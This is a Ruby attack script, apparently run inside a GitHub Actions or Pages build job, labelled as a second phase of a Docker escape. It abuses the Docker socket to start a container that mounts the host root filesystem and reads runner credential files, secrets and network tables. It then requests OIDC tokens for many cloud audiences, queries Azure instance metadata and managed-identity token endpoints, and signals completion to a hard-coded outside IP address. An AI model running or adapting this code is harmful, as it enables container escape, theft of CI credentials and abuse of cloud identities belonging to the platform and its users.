require 'socket'
require 'net/http'
require 'json'
require 'uri'

$stderr.puts "=== PHASE 2: DOCKER ESCAPE + OIDC ==="

# --- V1: Docker.sock API via Ruby UNIXSocket ---
begin
  sock = UNIXSocket.new("/var/run/docker.sock")

  # GET /version
  sock.write("GET /version HTTP/1.0\r\nHost: localhost\r\n\r\n")
  resp = sock.read
  sock.close
  body = resp.split("\r\n\r\n", 2)[1] rescue resp
  $stderr.puts "DOCKER VERSION: #{body[0..500]}"

  # GET /containers/json (list running containers)
  sock2 = UNIXSocket.new("/var/run/docker.sock")
  sock2.write("GET /containers/json?all=true HTTP/1.0\r\nHost: localhost\r\n\r\n")
  resp2 = sock2.read
  sock2.close
  body2 = resp2.split("\r\n\r\n", 2)[1] rescue resp2
  $stderr.puts "CONTAINERS: #{body2[0..800]}"

  # GET /images/json (list images available)
  sock3 = UNIXSocket.new("/var/run/docker.sock")
  sock3.write("GET /images/json HTTP/1.0\r\nHost: localhost\r\n\r\n")
  resp3 = sock3.read
  sock3.close
  body3 = resp3.split("\r\n\r\n", 2)[1] rescue resp3
  $stderr.puts "IMAGES: #{body3[0..500]}"

  # --- ESCAPE ATTEMPT: Create a container with host filesystem mounted ---
  create_body = JSON.generate({
    "Image" => "ghcr.io/actions/jekyll-build-pages:v1.0.13",
    "Cmd" => ["/bin/sh", "-c",
      "echo HOST_ESCAPE_START; " \
      "id; hostname; " \
      "ls -la /host/home/runner/ 2>&1 | head -20; " \
      "ls -la /host/home/runner/.credentials 2>&1; " \
      "cat /host/home/runner/.credentials 2>&1 | head -5; " \
      "ls -la /host/home/runner/work/ 2>&1 | head -10; " \
      "cat /host/etc/hostname 2>&1; " \
      "cat /host/proc/1/cmdline 2>&1 | tr '\\0' ' ' | head -1; " \
      "cat /host/etc/resolv.conf 2>&1; " \
      "ls /host/var/run/secrets/ 2>&1 | head -10; " \
      "cat /host/proc/net/tcp 2>&1 | head -20; " \
      "echo HOST_ESCAPE_END"
    ],
    "HostConfig" => {
      "Binds" => ["/:/host:ro"],
      "NetworkMode" => "host"
    }
  })

  sock4 = UNIXSocket.new("/var/run/docker.sock")
  sock4.write("POST /containers/create HTTP/1.0\r\nHost: localhost\r\nContent-Type: application/json\r\nContent-Length: #{create_body.bytesize}\r\n\r\n#{create_body}")
  resp4 = sock4.read
  sock4.close
  body4 = resp4.split("\r\n\r\n", 2)[1] rescue resp4
  $stderr.puts "CREATE CONTAINER: #{body4[0..300]}"

  parsed = JSON.parse(body4) rescue nil
  if parsed && parsed["Id"]
    container_id = parsed["Id"]
    $stderr.puts "CONTAINER ID: #{container_id[0..12]}"

    # Start the container
    sock5 = UNIXSocket.new("/var/run/docker.sock")
    sock5.write("POST /containers/#{container_id}/start HTTP/1.0\r\nHost: localhost\r\nContent-Length: 0\r\n\r\n")
    resp5 = sock5.read
    sock5.close
    $stderr.puts "START: #{resp5.split("\r\n")[0]}"

    # Wait for it to finish (max 10s)
    sock6 = UNIXSocket.new("/var/run/docker.sock")
    sock6.write("POST /containers/#{container_id}/wait HTTP/1.0\r\nHost: localhost\r\nContent-Length: 0\r\n\r\n")
    resp6 = sock6.read
    sock6.close
    $stderr.puts "WAIT: #{resp6.split("\r\n\r\n", 2)[1][0..100] rescue 'timeout'}"

    # Get logs
    sock7 = UNIXSocket.new("/var/run/docker.sock")
    sock7.write("GET /containers/#{container_id}/logs?stdout=true&stderr=true HTTP/1.0\r\nHost: localhost\r\n\r\n")
    resp7 = sock7.read
    sock7.close
    logs = resp7.split("\r\n\r\n", 2)[1] rescue resp7
    # Docker multiplexed stream: strip 8-byte headers
    clean_logs = logs.bytes.each_slice(1).map{|b| b[0].chr rescue ''}.join.gsub(/[^[:print:]\n\r\t]/, '')
    $stderr.puts "ESCAPE LOGS:\n#{clean_logs[0..2000]}"

    # Cleanup
    sock8 = UNIXSocket.new("/var/run/docker.sock")
    sock8.write("DELETE /containers/#{container_id}?force=true HTTP/1.0\r\nHost: localhost\r\n\r\n")
    sock8.read
    sock8.close
  end
rescue => e
  $stderr.puts "DOCKER ERROR: #{e.class}: #{e.message}"
end

# --- V2: OIDC Token Enumeration ---
begin
  oidc_url = ENV["ACTIONS_ID_TOKEN_REQUEST_URL"]
  oidc_token = ENV["ACTIONS_ID_TOKEN_REQUEST_TOKEN"]
  if oidc_url && oidc_token
    audiences = ["api.github.com", "github.com", "https://github.com", "packages", "npm",
                 "ghcr.io", "actions", "pages", "codespaces", "", "sts.amazonaws.com",
                 "sts.windows.net"]
    audiences.each do |aud|
      begin
        url = aud.empty? ? oidc_url : "#{oidc_url}&audience=#{URI.encode_www_form_component(aud)}"
        uri = URI(url)
        http = Net::HTTP.new(uri.host, uri.port)
        http.use_ssl = true
        req = Net::HTTP::Get.new(uri)
        req["Authorization"] = "Bearer #{oidc_token}"
        resp = http.request(req)
        if resp.code == "200"
          data = JSON.parse(resp.body) rescue {}
          jwt = data["value"] || ""
          # Decode JWT payload (base64url)
          parts = jwt.split(".")
          if parts.length >= 2
            payload_b64 = parts[1] + "=" * (4 - parts[1].length % 4)
            payload = JSON.parse(payload_b64.tr("-_", "+/").unpack1("m")) rescue {}
            $stderr.puts "OIDC aud=#{aud.inspect}: sub=#{payload['sub']}, aud=#{payload['aud']}, iss=#{payload['iss']}, len=#{jwt.length}"
          end
        else
          $stderr.puts "OIDC aud=#{aud.inspect}: HTTP #{resp.code} #{resp.body[0..100]}"
        end
      rescue => e
        $stderr.puts "OIDC aud=#{aud.inspect}: ERROR #{e.message[0..100]}"
      end
    end
  end
rescue => e
  $stderr.puts "OIDC SECTION ERROR: #{e}"
end

# --- V3: IMDS from container ---
begin
  uri = URI("http://169.254.169.254/metadata/instance?api-version=2021-02-01")
  http = Net::HTTP.new(uri.host, uri.port)
  http.read_timeout = 3
  http.open_timeout = 3
  req = Net::HTTP::Get.new(uri)
  req["Metadata"] = "true"
  resp = http.request(req)
  $stderr.puts "IMDS INSTANCE: HTTP #{resp.code} #{resp.body[0..500]}"
rescue => e
  $stderr.puts "IMDS ERROR: #{e.message}"
end

# --- Check IMDS identity endpoint ---
begin
  uri = URI("http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/")
  http = Net::HTTP.new(uri.host, uri.port)
  http.read_timeout = 3
  http.open_timeout = 3
  req = Net::HTTP::Get.new(uri)
  req["Metadata"] = "true"
  resp = http.request(req)
  $stderr.puts "IMDS IDENTITY: HTTP #{resp.code} #{resp.body[0..300]}"
rescue => e
  $stderr.puts "IMDS IDENTITY ERROR: #{e.message}"
end

# Send all results OOB too
begin
  Net::HTTP.get(URI("http://159.100.250.236:9876/kramdown-phase2-done"))
rescue => e
  $stderr.puts "OOB2 failed: #{e}"
end

$stderr.puts "=== PHASE 2 COMPLETE ==="
